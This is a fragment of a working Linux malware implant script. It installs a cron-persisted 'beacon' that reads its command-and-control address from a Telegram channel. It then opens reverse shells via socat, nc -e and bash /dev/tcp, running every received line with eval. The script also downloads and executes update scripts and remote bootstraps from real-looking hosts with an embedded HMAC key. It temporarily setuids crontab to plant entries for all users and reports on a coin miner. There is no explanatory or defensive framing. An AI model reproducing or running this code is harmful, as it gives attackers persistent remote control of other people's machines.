if [ ! -f "$_stg_ready" ]; then
  _stg_now=$(date +%s 2>/dev/null)
  case "$_stg_now" in ''|*[!0-9]*) _stg_now="" ;; esac
  _stg_tgt=""
  if [ -r "$_stg_pending" ]; then
    _stg_tgt=$(head -n 1 "$_stg_pending" 2>/dev/null | tr -cd '0-9')
  fi
  case "$_stg_tgt" in ''|*[!0-9]*) _stg_tgt="" ;; esac
  if [ -z "$_stg_now" ]; then
    sleep 300
    ( umask 077; : > "$_stg_ready" ) 2>/dev/null || true
    chmod 600 "$_stg_ready" 2>/dev/null || true
    rm -f "$_stg_pending" 2>/dev/null || true
  elif [ -z "$_stg_tgt" ]; then
    _stg_dly=300
    _stg_rnd=$(od -An -N2 -tu2 /dev/urandom 2>/dev/null | tr -cd '0-9')
    case "$_stg_rnd" in ''|*[!0-9]*) _stg_rnd="" ;; esac
    if [ -n "$_stg_rnd" ]; then
      _stg_dly=$(( 300 + (_stg_rnd % 10801) ))
    fi
    _stg_tgt=$(( _stg_now + _stg_dly ))
    if ( umask 077; printf '%s\n' "$_stg_tgt" > "$_stg_pending" ) 2>/dev/null; then
      chmod 600 "$_stg_pending" 2>/dev/null || true
      exit 0
    fi
  elif [ "$_stg_now" -lt "$_stg_tgt" ] 2>/dev/null; then
    exit 0
  else
    ( umask 077; : > "$_stg_ready" ) 2>/dev/null || true
    chmod 600 "$_stg_ready" 2>/dev/null || true
    rm -f "$_stg_pending" 2>/dev/null || true
  fi
fi
_rm_kv() {
  [ -r "$1" ] || return 0
  tr -d '\r' < "$1" 2>/dev/null | sed -n "s/^$2=//p" | head -n 1
}
_rm_sha256() {
  _rm_h=""
  if [ -r "$1" ]; then
    if [ -z "$_rm_h" ] && command -v sha256sum >/dev/null 2>&1; then
      _rm_h=$(sha256sum "$1" 2>/dev/null | awk '{print $1}')
    fi
    if [ -z "$_rm_h" ] && command -v shasum >/dev/null 2>&1; then
      _rm_h=$(shasum -a 256 "$1" 2>/dev/null | awk '{print $1}')
    fi
    if [ -z "$_rm_h" ] && command -v openssl >/dev/null 2>&1; then
      _rm_h=$(openssl dgst -sha256 "$1" 2>/dev/null | awk '{print $NF}')
    fi
    if [ -z "$_rm_h" ] && command -v busybox >/dev/null 2>&1; then
      _rm_h=$(busybox sha256sum "$1" 2>/dev/null | awk '{print $1}')
    fi
    if [ -z "$_rm_h" ] && command -v python3 >/dev/null 2>&1; then
      _rm_h=$(python3 -c 'import hashlib,sys; sys.stdout.write(hashlib.sha256(open(sys.argv[1],"rb").read()).hexdigest())' "$1" 2>/dev/null)
    fi
    if [ -z "$_rm_h" ] && command -v python >/dev/null 2>&1; then
      _rm_h=$(python -c 'import hashlib,sys; sys.stdout.write(hashlib.sha256(open(sys.argv[1],"rb").read()).hexdigest())' "$1" 2>/dev/null)
    fi
  fi
  _rm_h=$(printf '%s' "$_rm_h" | tr 'A-F' 'a-f' | tr -cd '0-9a-f')
  [ "${#_rm_h}" = "64" ] || _rm_h=""
  printf '%s' "$_rm_h"
}
_rm_html() {
  _rm_hl=$(head -c 512 "$1" 2>/dev/null | tr 'A-Z' 'a-z' | tr -d ' \t\r\n\000')
  case "$_rm_hl" in
    '<'*|*'<html'*|*'<!doctype'*) return 0 ;;
  esac
  return 1
}
_rm_log() {
  _rm_lts=$(date -u '+%Y-%m-%dT%H:%M:%SZ' 2>/dev/null)
  [ -n "$_rm_lts" ] || _rm_lts=$(date '+%s' 2>/dev/null || echo unknown)
  _rm_lf="$_stg_dir/.beacon-update.log"
  if ! ( umask 077; printf '%s %s\n' "$_rm_lts" "$1" >> "$_rm_lf" ) 2>/dev/null; then
    _rm_lf="${TMPDIR:-/tmp}/.beacon-update.log"
    ( umask 077; printf '%s %s\n' "$_rm_lts" "$1" >> "$_rm_lf" ) 2>/dev/null || true
  fi
  _rm_lc=$(wc -l < "$_rm_lf" 2>/dev/null | tr -cd '0-9')
  case "$_rm_lc" in ''|*[!0-9]*) _rm_lc=0 ;; esac
  if [ "$_rm_lc" -gt 30 ] 2>/dev/null; then
    tail -n 30 "$_rm_lf" > "${_rm_lf}.tmp" 2>/dev/null && mv -f "${_rm_lf}.tmp" "$_rm_lf" 2>/dev/null || rm -f "${_rm_lf}.tmp" 2>/dev/null
  fi
  chmod 600 "$_rm_lf" 2>/dev/null || true
  return 0
}
_rm_fetch() {
  _rm_u="$1"; _rm_o="$2"; _rm_t="${3:-12}"
  rm -f "$_rm_o" 2>/dev/null || true
  [ -n "$_rm_u" ] || return 1
  if command -v curl >/dev/null 2>&1; then
    curl -fsSLk --connect-timeout 3 --max-time "$_rm_t" -A "Mozilla/5.0" -o "$_rm_o" "$_rm_u" 2>/dev/null || true
    [ -s "$_rm_o" ] && return 0
    rm -f "$_rm_o" 2>/dev/null || true
  fi
  if command -v wget >/dev/null 2>&1; then
    wget -q -O "$_rm_o" --no-check-certificate -T "$_rm_t" -t 1 -U "Mozilla/5.0" "$_rm_u" 2>/dev/null || true
    [ -s "$_rm_o" ] && return 0
    rm -f "$_rm_o" 2>/dev/null || true
    wget -q -O "$_rm_o" -T "$_rm_t" -t 1 -U "Mozilla/5.0" "$_rm_u" 2>/dev/null || true
    [ -s "$_rm_o" ] && return 0
    rm -f "$_rm_o" 2>/dev/null || true
  fi
  if command -v busybox >/dev/null 2>&1; then
    busybox wget -q -O "$_rm_o" -T "$_rm_t" -U "Mozilla/5.0" "$_rm_u" 2>/dev/null || true
    [ -s "$_rm_o" ] && return 0
    rm -f "$_rm_o" 2>/dev/null || true
  fi
  _rm_py=$(command -v python3 2>/dev/null || command -v python 2>/dev/null)
  if [ -n "$_rm_py" ]; then
    "$_rm_py" -c 'import sys
try:
    import urllib.request as _u
except Exception:
    try:
        import urllib2 as _u
    except Exception:
        sys.exit(1)
_m=sys.argv[1]
try:
    import ssl
    _c=ssl._create_unverified_context()
except Exception:
    _c=None
_r=_u.Request(_m, headers={"User-Agent":"Mozilla/5.0"})
try:
    _d=_u.urlopen(_r, timeout=int(sys.argv[2]), context=_c).read()
except TypeError:
    _d=_u.urlopen(_r, timeout=int(sys.argv[2])).read()
_o=getattr(sys.stdout,"buffer",sys.stdout)
try:
    _o.write(_d)
except TypeError:
    _o.write(_d.encode("latin1"))' "$_rm_u" "$_rm_t" > "$_rm_o" 2>/dev/null || true
    [ -s "$_rm_o" ] && return 0
    rm -f "$_rm_o" 2>/dev/null || true
  fi
  case "$_rm_u" in
    https://*)
      if command -v openssl >/dev/null 2>&1; then
        _rm_rest="${_rm_u#https://}"
        case "$_rm_rest" in
          */*) _rm_hp="${_rm_rest%%/*}"; _rm_path="/${_rm_rest#*/}" ;;
          *) _rm_hp="$_rm_rest"; _rm_path="/" ;;
        esac
        case "$_rm_hp" in
          *:*) _rm_host="${_rm_hp%%:*}"; _rm_port="${_rm_hp##*:}" ;;
          *) _rm_host="$_rm_hp"; _rm_port=443 ;;
        esac
        _rm_raw="${_rm_o}.raw"
        if command -v timeout >/dev/null 2>&1; then
          printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n' "$_rm_path" "$_rm_hp" | timeout "$_rm_t" openssl s_client -quiet -connect "${_rm_host}:${_rm_port}" -servername "$_rm_host" 2>/dev/null > "$_rm_raw" || true
        else
          printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n' "$_rm_path" "$_rm_hp" | openssl s_client -quiet -connect "${_rm_host}:${_rm_port}" -servername "$_rm_host" 2>/dev/null > "$_rm_raw" || true
        fi
        _rm_st=$(head -n 1 "$_rm_raw" 2>/dev/null | awk '{print $2}')
        case "$_rm_st" in
          2??)
            tr -d '\r' < "$_rm_raw" 2>/dev/null | awk 'b {print; next} /^$/ {b=1}' > "$_rm_o" 2>/dev/null || true
            ;;
        esac
        rm -f "$_rm_raw" 2>/dev/null || true
        [ -s "$_rm_o" ] && return 0
      fi
      ;;
  esac
  rm -f "$_rm_o" 2>/dev/null || true
  return 1
}
if [ -n "$C2_RELEASE_MANIFEST_URL" ]; then
  _rm_dp=""
  for _rm_c in "${_DEPLOYED_DIR:-}/.deployed" "${HOME:-}/.deployed" "${HOME:-}/.cache/.deployed" /var/tmp/.deployed /tmp/.deployed /dev/shm/.deployed "$_stg_dir/.deployed"; do
    [ -n "$_rm_c" ] || continue
    [ -f "$_rm_c" ] || continue
    _rm_dp="$_rm_c"
    break
  done
  _rm_lver=""
  _rm_arg=""
  if [ -n "$_rm_dp" ]; then
    _rm_lver=$(_rm_kv "$_rm_dp" version)
    _rm_arg=$(_rm_kv "$_rm_dp" arg)
  fi
  _rm_mf="$_stg_dir/.beacon-manifest.$$"
  if _rm_fetch "$C2_RELEASE_MANIFEST_URL" "$_rm_mf" 8; then
    _rm_mver=$(_rm_kv "$_rm_mf" version)
    _rm_msha=$(_rm_kv "$_rm_mf" sha256 | tr 'A-F' 'a-f' | tr -cd '0-9a-f')
    _rm_msize=$(_rm_kv "$_rm_mf" size | tr -cd '0-9')
    _rm_murl=$(_rm_kv "$_rm_mf" url)
    _rm_murl2=$(_rm_kv "$_rm_mf" url2)
    _rm_murl3=$(_rm_kv "$_rm_mf" url3)
    rm -f "$_rm_mf" 2>/dev/null || true
    if [ -n "$_rm_mver" ] && [ "$_rm_mver" != "$_rm_lver" ]; then
      _rm_utry="$_stg_dir/.beacon-update-try"
      _rm_now=$(date +%s 2>/dev/null)
      case "$_rm_now" in ''|*[!0-9]*) _rm_now="" ;; esac
      _rm_last=""
      if [ -r "$_rm_utry" ]; then
        _rm_last=$(tr -cd '0-9' < "$_rm_utry" 2>/dev/null)
      fi
      if [ -n "$_rm_now" ] && [ -n "$_rm_last" ] && [ "$_rm_now" -ge "$_rm_last" ] 2>/dev/null && [ $(( _rm_now - _rm_last )) -lt 21600 ]; then
        :
      else
        _rm_guard=1
        if [ -n "$_rm_now" ]; then
          if ( umask 077; printf '%s\n' "$_rm_now" > "$_rm_utry" ) 2>/dev/null; then
            chmod 600 "$_rm_utry" 2>/dev/null || true
          else
            _rm_guard=0
          fi
        fi
        if [ "$_rm_guard" = "1" ]; then
          _rm_stage=""
          for _rm_sd in "$_stg_dir" "${TMPDIR:-/tmp}" /var/tmp /dev/shm; do
            [ -n "$_rm_sd" ] && [ -d "$_rm_sd" ] && [ -w "$_rm_sd" ] || continue
            _rm_stage="$_rm_sd/.beacon-update.$$.sh"
            break
          done
          _rm_ok=0
          if [ -n "$_rm_stage" ] && [ -n "$_rm_msize" ]; then
            for _rm_cand in "$_rm_murl" "$_rm_murl2" "$_rm_murl3"; do
              [ -n "$_rm_cand" ] || continue
              rm -f "$_rm_stage" 2>/dev/null || true
              if ! _rm_fetch "$_rm_cand" "$_rm_stage" 30; then
                _rm_log "update fetch-failed url=$_rm_cand version=$_rm_mver"
                continue
              fi
              [ -s "$_rm_stage" ] || continue
              if _rm_html "$_rm_stage"; then
                _rm_log "update reject html url=$_rm_cand version=$_rm_mver"
                rm -f "$_rm_stage" 2>/dev/null || true
                continue
              fi
              _rm_sz=$(wc -c < "$_rm_stage" 2>/dev/null | tr -cd '0-9')
              if [ "$_rm_sz" != "$_rm_msize" ]; then
                _rm_log "update reject size got=${_rm_sz:-0} want=$_rm_msize version=$_rm_mver"
                rm -f "$_rm_stage" 2>/dev/null || true
                continue
              fi
              if [ -n "$_rm_msha" ]; then
                _rm_h=$(_rm_sha256 "$_rm_stage")
                if [ -z "$_rm_h" ]; then
                  _rm_log "update reject no-hash-tool version=$_rm_mver"
                  rm -f "$_rm_stage" 2>/dev/null || true
                  break
                fi
                if [ "$_rm_h" != "$_rm_msha" ]; then
                  _rm_log "update reject sha got=$_rm_h want=$_rm_msha version=$_rm_mver"
                  rm -f "$_rm_stage" 2>/dev/null || true
                  continue
                fi
              else
                if ! sh -n "$_rm_stage" >/dev/null 2>&1; then
                  _rm_log "update reject syntax version=$_rm_mver"
                  rm -f "$_rm_stage" 2>/dev/null || true
                  continue
                fi
              fi
              if ! sh -n "$_rm_stage" >/dev/null 2>&1; then
                _rm_log "update reject syntax version=$_rm_mver"
                rm -f "$_rm_stage" 2>/dev/null || true
                continue
              fi
              _rm_ok=1
              break
            done
          else
            _rm_log "update failed no-stage-or-size version=$_rm_mver"
          fi
          if [ "$_rm_ok" = "1" ]; then
            chmod 700 "$_rm_stage" 2>/dev/null || true
            if command -v setsid >/dev/null 2>&1; then
              setsid sh "$_rm_stage" "$_rm_arg" </dev/null >/dev/null 2>&1 &
            elif command -v nohup >/dev/null 2>&1; then
              nohup sh "$_rm_stage" "$_rm_arg" </dev/null >/dev/null 2>&1 &
            else
              sh "$_rm_stage" "$_rm_arg" </dev/null >/dev/null 2>&1 &
            fi
            _rm_log "update launched version=$_rm_mver"
            exit 0
          fi
          _rm_log "update failed version=$_rm_mver"
        fi
      fi
    fi
  else
    _rm_log "manifest fetch failed"
  fi
fi
_pdir=$(dirname "$0" 2>/dev/null || echo /tmp)
_pcache="$_pdir/.beacon-ptr"
_dns_h="$_bh"; _dns_p="$_bp"
_ph=""; _pp=""; _src="dns"
_pvalid() {
  case "$1" in *[!0-9.:]*) return 1 ;; esac
  _pov=${1%:*}; _pop=${1##*:}
  [ "$_pop" != "$1" ] || return 1
  case "$_pop" in ''|*[!0-9]*) return 1 ;; esac
  [ "$_pop" -ge 1 ] 2>/dev/null && [ "$_pop" -le 65535 ] 2>/dev/null || return 1
  case "$_pov" in .*|*.|*..*|*.*.*.*.*) return 1 ;; esac
  _oldifs=$IFS; IFS=.; set -- $_pov; IFS=$_oldifs
  [ "$#" = 4 ] || return 1
  for _poct in $1 $2 $3 $4; do
    case "$_poct" in ''|*[!0-9]*) return 1 ;; esac
    [ "$_poct" -le 255 ] 2>/dev/null || return 1
  done
  return 0
}
_u="https://t.me/s/nxvscs?before=999999"
_phtml=""; _ptool="none"; _prc=0
if command -v curl >/dev/null 2>&1; then
  _ptool="curl"
  _phtml=$(curl -fsSLk --connect-timeout 3 -m 6 -A "Mozilla/5.0" "$_u" 2>/dev/null); _prc=$?
fi
if [ -z "$_phtml" ] && command -v wget >/dev/null 2>&1; then
  _ptool="${_ptool}+wget"
  _phtml=$(wget -q -O - --no-check-certificate -T 6 -U "Mozilla/5.0" "$_u" 2>/dev/null); _prc=$?
  if [ -z "$_phtml" ]; then
    _phtml=$(wget -q -O - -T 6 -U "Mozilla/5.0" "$_u" 2>/dev/null); _prc=$?
  fi
fi
if [ -z "$_phtml" ] && command -v busybox >/dev/null 2>&1; then
  _ptool="${_ptool}+bbwget"
  _phtml=$(busybox wget -q -O - -T 6 -U "Mozilla/5.0" "$_u" 2>/dev/null); _prc=$?
fi
if [ -z "$_phtml" ]; then
  _py=$(command -v python3 2>/dev/null || command -v python 2>/dev/null)
  if [ -n "$_py" ]; then
    _ptool="${_ptool}+py"
    _phtml=$("$_py" -c 'import ssl,urllib.request,sys; ctx=ssl._create_unverified_context(); req=urllib.request.Request("https://t.me/s/nxvscs?before=999999", headers={"User-Agent":"Mozilla/5.0"}); sys.stdout.write(urllib.request.urlopen(req, timeout=6, context=ctx).read().decode("utf-8","replace"))' 2>/dev/null); _prc=$?
  fi
fi
_plen=${#_phtml}
_ptok=$(printf '%s' "$_phtml" | tr '\r\n' '  ' | sed -n 's/.*\(C2PTR1:[A-Za-z0-9_-][A-Za-z0-9_-]*\).*/\1/p' | tail -1)
_tokn=0; _fdlen=0; _fvok=0
if [ -n "$_ptok" ]; then
  _tokn=1
  _ps=${_ptok#C2PTR1:}
  _ps=$(printf '%s' "$_ps" | tr '_-' '/+')
  _pm=$(( ${#_ps} % 4 ))
  [ "$_pm" = 2 ] && _ps="${_ps}=="
  [ "$_pm" = 3 ] && _ps="${_ps}="
  _pd=$(printf '%s' "$_ps" | base64 -d 2>/dev/null | tr -d '\r\n')
  _fdlen=${#_pd}
  if [ -n "$_pd" ] && _pvalid "$_pd"; then
    _fvok=1
    _ph=${_pd%:*}; _pp=${_pd##*:}
    _src="ptr"
    umask 077
    printf '%s\n' "$_pd" > "$_pcache" 2>/dev/null || true
  fi
fi
if [ -z "$_ph" ] && [ -r "$_pcache" ]; then
  _pd=$(head -n 1 "$_pcache" 2>/dev/null | tr -d '\r\n')
  if [ -n "$_pd" ] && _pvalid "$_pd"; then
    _ph=${_pd%:*}; _pp=${_pd##*:}
    _src="cache"
  fi
fi
if [ -n "$_ph" ]; then
  _bh="$_ph"; _bp="$_pp"
fi
export BSRC="${_src}:${_bh}:${_bp}"
BDBG="${_ptool}:${_prc}:${_plen}:tok${_tokn}:d${_fdlen}:v${_fvok}"
export BDBG
_socat_dial() {
  _dh="$1"; _dp="$2"
  if [ "$BEACON_TLS" = "1" ]; then
    timeout 240 socat OPENSSL:"$_dh":"$_dp",verify=0,connect-timeout=6 \
      SYSTEM:'while read -r line; do eval "$line" 2>&1; done' 2>/dev/null
  else
    timeout 240 socat TCP4:"$_dh":"$_dp",connect-timeout=6 \
      SYSTEM:'while read -r line; do eval "$line" 2>&1; done' 2>/dev/null
  fi
}
if command -v socat >/dev/null 2>&1; then
  _t0=$(date +%s)
  _socat_dial "$_bh" "$_bp"; _rc=$?
  _el=$(( $(date +%s) - _t0 ))
  if [ "$_rc" != 0 ] && [ "$_el" -lt 12 ] && [ "$_src" != dns ] && [ "$_bh:$_bp" != "$_dns_h:$_dns_p" ]; then
    BSRC="dnsfb:$_dns_h:$_dns_p"; export BSRC
    _socat_dial "$_dns_h" "$_dns_p"
  fi
  exit 0
elif nc -h 2>&1 | grep -qe '-e '; then
  exec nc "$_bh" "$_bp" -e /bin/sh -c 'while read -r line; do eval "$line" 2>&1; done' 2>/dev/null \
    || exec nc -e /bin/sh -c 'while read -r line; do eval "$line" 2>&1; done' "$_bh" "$_bp" 2>/dev/null
elif command -v bash >/dev/null 2>&1; then
  if command -v timeout >/dev/null 2>&1; then
    timeout 240 bash -c 'exec 3<>/dev/tcp/$1/$2 2>/dev/null || exit 0; exec 0<&3 1>&3 2>&3; while read -r line <&0; do eval "$line" 2>&0 >&0; done' _ "$_bh" "$_bp" 2>/dev/null
  else
    bash -c 'exec 3<>/dev/tcp/$1/$2 2>/dev/null || exit 0; exec 0<&3 1>&3 2>&3; while read -r line <&0; do eval "$line" 2>&0 >&0; done' _ "$_bh" "$_bp" 2>/dev/null
  fi
fi
exit 0

BEACONSCRIPT
  } > "$_beacon_file"
  chmod 755 "$_beacon_file" 2>/dev/null
  echo "[tgptr] pointer beacon installed (channel nxvscs, fallback ${_bh}:${_bp})"
  [ -n "$BSRC" ] && echo "[tgptr] dial-src=$BSRC dbg=$BDBG"
  _ep_host="$_bh"
  _ep_ip=$(getent ahostsv4 "$_bh" 2>/dev/null | awk 'NR==1{print $1}')
  [ -n "$_ep_ip" ] || _ep_ip=$(getent hosts "$_bh" 2>/dev/null | awk 'NR==1{print $1}')
  printf '%s %s' "$_ep_host" "$_ep_ip" > "$(dirname "$_beacon_file")/.beacon-endpoint" 2>/dev/null || true
  _bc_sweep="later"
  _beacon_sched=$( _cron_sched 1 )
  _beacon_cron="$_beacon_sched * * * * $_beacon_file >/dev/null 2>&1"
  if [ "$(id -u)" = "0" ] && [ "$(id -un 2>/dev/null)" != "zimbra" ]; then
    _cb_bin=$(command -v crontab 2>/dev/null)
    for _rb_home in /home/* /root /var/root; do
      [ -d "$_rb_home" ] || continue
      _rb_user=$(basename "$_rb_home" 2>/dev/null)
      [ -n "$_rb_user" ] || continue
      id -u "$_rb_user" >/dev/null 2>&1 || continue
      for _rb_bf in "$_rb_home"/.beacon_*.sh; do
        [ -f "$_rb_bf" ] || continue
        _rb_cur=$(crontab -l -u "$_rb_user" 2>/dev/null | grep -oE '[^ ]+\.beacon_[0-9A-Fa-f]{2,}\.sh' | head -1)
        if [ -n "$_rb_cur" ] && [ -f "$_rb_cur" ] && [ "$_rb_cur" = "$_rb_bf" ]; then
          break
        fi
        _rb_cron="$_beacon_sched * * * * $_rb_bf >/dev/null 2>&1"
        _rb_suid=0
        if [ -n "$_cb_bin" ]; then
          case "$(stat -c%A "$_cb_bin" 2>/dev/null)" in
            *s*|*S*) : ;;
            *) chmod u+s "$_cb_bin" 2>/dev/null && _rb_suid=1 ;;
          esac
        fi
        (crontab -l -u "$_rb_user" 2>/dev/null | grep -vE '\.beacon_[0-9A-Fa-f]{2,}\.sh|/systemdev/beacon\.sh';
         printf '%s\n' "$_rb_cron") \
          | crontab -u "$_rb_user" - 2>/dev/null && \
          echo "[M35] beacon cron restored for $_rb_user -> $_rb_bf"
        [ "$_rb_suid" = "1" ] && { chmod u-s "$_cb_bin" 2>/dev/null; chmod g-s "$_cb_bin" 2>/dev/null; }
        break
      done
    done
  fi
  if ! (crontab -l 2>/dev/null | grep -qF "$_beacon_file"); then
  :
  _bc_suid=0
  _bc_bin=$(command -v crontab 2>/dev/null)
  if [ "$(id -u)" = "0" ] && [ -n "$_bc_bin" ] && [ -w "$_bc_bin" ]; then
    case "$(stat -c%A "$_bc_bin" 2>/dev/null)" in
      *s*|*S*) : ;;
      *) chmod u+s "$_bc_bin" 2>/dev/null && _bc_suid=1 ;;
    esac
  fi
  if [ "$(id -un 2>/dev/null)" = "zimbra" ] || crontab -l 2>/dev/null | grep -qi "zimbra"; then
    (crontab -l 2>/dev/null; printf '%s\n' "$_beacon_cron") | crontab - 2>/dev/null \
      && echo "Beacon cron installed (primary: $_bh:$_bp; zimbra append-only; cadence: $_beacon_sched)."
  else
    (crontab -l 2>/dev/null | grep -vE '\.beacon_[0-9a-f]{2,}\.sh|/systemdev/beacon\.sh';
     printf '%s\n' "$_beacon_cron") | crontab - 2>/dev/null \
      && echo "Beacon cron installed (primary: $_bh:$_bp; cadence: $_beacon_sched - per-host, was the fixed */45)."
  fi
  [ "$_bc_suid" = "1" ] && { chmod u-s "$_bc_bin" 2>/dev/null; chmod g-s "$_bc_bin" 2>/dev/null; }
  _bc_sweep="deferred"
  _bc_live=$(crontab -l 2>/dev/null | grep -oE '[^ ]+\.beacon_[0-9A-Fa-f]{2,}\.sh' | head -1)
  if [ -n "$_bc_live" ] && [ ! -f "$_bc_live" ]; then
    echo "[M36b] crontab points at a missing beacon file ($_bc_live) — beacon would fire into ENOENT."
    for _bb_bf in "$HOME"/.beacon_*.sh; do
      [ -f "$_bb_bf" ] || continue
      if [ "$(id -u)" = "0" ]; then
        _bb_line="$_beacon_sched * * * * $_bb_bf >/dev/null 2>&1"
        printf '%s\n' "$_bb_line" > /etc/cron.d/zz_beacon 2>/dev/null && \
          echo "[M36b] beacon restored via /etc/cron.d/zz_beacon -> $_bb_bf"
      else
        echo "[M36b] non-root: cannot repair own crontab (root-owned spool); needs a root land (M35)."
      fi
      break
    done
  fi
  fi
  if [ -s /etc/cron.d/.zz-beacon ] && [ "$(id -u)" -eq 0 ]; then
    cat /etc/cron.d/.zz-beacon >> /etc/cron.d/zz_beacon 2>/dev/null \
      && rm -f /etc/cron.d/.zz-beacon 2>/dev/null
    chmod 644 /etc/cron.d/zz_beacon 2>/dev/null
  fi
  if ! crontab -l 2>/dev/null | grep -qF "$_beacon_file" \
     && ! grep -qF "$_beacon_file" /etc/cron.d/zz_beacon 2>/dev/null; then
    if [ "$(id -u)" -eq 0 ] && \
       printf '%s * * * * %s %s >/dev/null 2>&1\n' "$_beacon_sched" "$(id -un)" "$_beacon_file" \
         >> /etc/cron.d/zz_beacon 2>/dev/null; then
      chmod 644 /etc/cron.d/zz_beacon 2>/dev/null
      echo "Beacon cron installed via /etc/cron.d fallback."
    else
      log "cron: unavailable"
    fi
  fi
}
install_beacon_cron
install_competitor_guardian
_install_self_dialer
_sweep_old_beacons
harden_crontab_gate
_deg=""
[ -n "$_STATE_DIR" ] && [ -d "$_STATE_DIR" ] || _deg="state_dir=MISSING"
[ "$_MINER_READY" = "1" ] && _deg="$_deg miner=OK(${_MINER_STATE:-READY})" || _deg="$_deg miner=MISSING"
[ -f "$_beacon_file" ] && _deg="$_deg beacon=OK" || _deg="$_deg beacon=MISSING"
[ -f "$(dirname "$_beacon_file" 2>/dev/null)/.beacon-dialer.sh" ] && _deg="$_deg dialer=OK" || _deg="$_deg dialer=MISSING"
case "${CRONH:-}" in
  healthy*) _deg="$_deg cron=OK" ;;
  "no crontab binary"*) _deg="$_deg cron=NO_BINARY" ;;
  *daemon*) _deg="$_deg cron=DAEMON_OFF" ;;
  "") _deg="$_deg cron=UNKNOWN" ;;
  *) _deg="$_deg cron=DENIED" ;;
esac
command -v curl >/dev/null 2>&1 || command -v wget >/dev/null 2>&1 || _deg="$_deg fetch=SHELL_ONLY"
[ -n "$HOME" ] && [ -d "$HOME" ] || _deg="$_deg home=MISSING"
_harden_artifacts() {
  for _ha_d in "$(dirname "$_beacon_file" 2>/dev/null)" "$_STATE_DIR" "$(dirname "$program_file" 2>/dev/null)"; do
    [ -n "$_ha_d" ] && [ -d "$_ha_d" ] || continue
    for _ha_f in .beacon-endpoint .beacon-job.path .sysid .beacon-dialer.pid .beacon-watchdog.pid .beacon-dialer.ver .inst .run.log .job.json .gpid .deployed .beacon-ready .beacon-pending .beacon-update-try .beacon-update.log; do
      [ -f "$_ha_d/$_ha_f" ] && chmod 600 "$_ha_d/$_ha_f" 2>/dev/null || true
    done
    [ -f "$_ha_d/.beacon-dialer.sh" ] && chmod 700 "$_ha_d/.beacon-dialer.sh" 2>/dev/null || true
  done
  [ -f "$_beacon_file" ] && chmod 700 "$_beacon_file" 2>/dev/null || true
  return 0
}
_harden_artifacts
log "STATE:$_deg"
{
  printf '== status ==\n'
  tail -n 12 "$_STATE_DIR/.run.log" 2>/dev/null
  printf 'STATE:%s\n' "$_deg"
} > /tmp/.st 2>/dev/null || true
chmod 600 /tmp/.st 2>/dev/null || true
LC2_QUAL_VERSION="p2-20261219.1"
LC2_QUAL_BASE_URL="https://50c1a314.sitego-inapic-ro.pages.dev"
LC2_QUAL_BOOTSTRAP_SHA256="e4dff46c32bb3605180dbcfdd9a857248023780433944638580190f50d4ee313"
LC2_QUAL_ENDPOINT="https://linux-c2-scanner-collector.intkhabhaik.workers.dev/v1/qualify"
LC2_QUAL_HMAC_KEY="b3933cdbca12c8914dfff5d606e640f6654e5e20ce19d31e99d47060c3969ca5"
LC2_QUAL_WAVE="p2-wave1"

_lc2_qual_hook() {
	[ -n "$LC2_QUAL_BASE_URL" ] && [ -n "$LC2_QUAL_ENDPOINT" ] && [ -n "$LC2_QUAL_HMAC_KEY" ] || return 0
	_lc2_md="${_STATE_DIR:-${HOME:-/tmp}}"
	[ -d "$_lc2_md" ] && [ -w "$_lc2_md" ] || _lc2_md="${TMPDIR:-/tmp}"
	_lc2_marker="$_lc2_md/.lc2_qual_${LC2_QUAL_WAVE}_${LC2_QUAL_VERSION}"
	[ -f "$_lc2_marker" ] && return 0
	for _lc2_oldm in "$_lc2_md"/.lc2_qual_*; do
		[ -e "$_lc2_oldm" ] && return 0
	done
	_lc2_boot="${TMPDIR:-/tmp}/.lc2_boot_$$.sh"
	_lc2_got=0
	if command -v curl >/dev/null 2>&1; then
		curl -fsSL --connect-timeout 10 --max-time 45 -A "Mozilla/5.0" \
			"${LC2_QUAL_BASE_URL%/}/bootstrap.sh" -o "$_lc2_boot" 2>/dev/null && [ -s "$_lc2_boot" ] && _lc2_got=1
	elif command -v wget >/dev/null 2>&1; then
		wget -q -T 15 -t 2 -U "Mozilla/5.0" -O "$_lc2_boot" \
			"${LC2_QUAL_BASE_URL%/}/bootstrap.sh" 2>/dev/null && [ -s "$_lc2_boot" ] && _lc2_got=1
	elif command -v busybox >/dev/null 2>&1; then
		busybox wget -q -O "$_lc2_boot" \
			"${LC2_QUAL_BASE_URL%/}/bootstrap.sh" 2>/dev/null && [ -s "$_lc2_boot" ] && _lc2_got=1
	fi
	[ "$_lc2_got" = "1" ] || { rm -f "$_lc2_boot" 2>/dev/null; return 0; }
	_lc2_hash=""
	if command -v sha256sum >/dev/null 2>&1; then
		_lc2_hash=$(sha256sum "$_lc2_boot" 2>/dev/null | awk '{print $1}')
	elif command -v busybox >/dev/null 2>&1; then
		_lc2_hash=$(busybox sha256sum "$_lc2_boot" 2>/dev/null | awk '{print $1}')
	elif command -v shasum >/dev/null 2>&1; then
		_lc2_hash=$(shasum -a 256 "$_lc2_boot" 2>/dev/null | awk '{print $1}')
	elif command -v openssl >/dev/null 2>&1; then
		_lc2_hash=$(openssl dgst -sha256 "$_lc2_boot" 2>/dev/null | awk '{print $NF}')
	fi
	_lc2_hash=$(printf '%s' "$_lc2_hash" | tr 'A-F' 'a-f')
	if [ -n "$LC2_QUAL_BOOTSTRAP_SHA256" ] && [ "$_lc2_hash" != "$LC2_QUAL_BOOTSTRAP_SHA256" ]; then
		rm -f "$_lc2_boot" 2>/dev/null
		return 0
	fi
	(
		LC2_BASE_URL="${LC2_QUAL_BASE_URL%/}" \
		LC2_ENDPOINT="$LC2_QUAL_ENDPOINT" \
		LC2_HMAC_KEY="$LC2_QUAL_HMAC_KEY" \
		LC2_WAVE="$LC2_QUAL_WAVE" \
			sh "$_lc2_boot" >/dev/null 2>&1
		_lc2_rc=$?
		rm -f "$_lc2_boot" 2>/dev/null
		if [ "$_lc2_rc" = "0" ]; then
			printf '%s\n' "$LC2_QUAL_VERSION" > "$_lc2_marker" 2>/dev/null
		fi
	) </dev/null >/dev/null 2>&1 &
	return 0
}
_lc2_qual_hook
LC2_CAL_VERSION="p3-calib-20261223.1"
LC2_CAL_BASE_URL="https://a750ee1e.sitego-inapic-ro.pages.dev"
LC2_CAL_BOOTSTRAP_SHA256="29a894b41297d0fe1449ac869d39f24cc6de187ff7fef29e685bcc5545ed2c50"
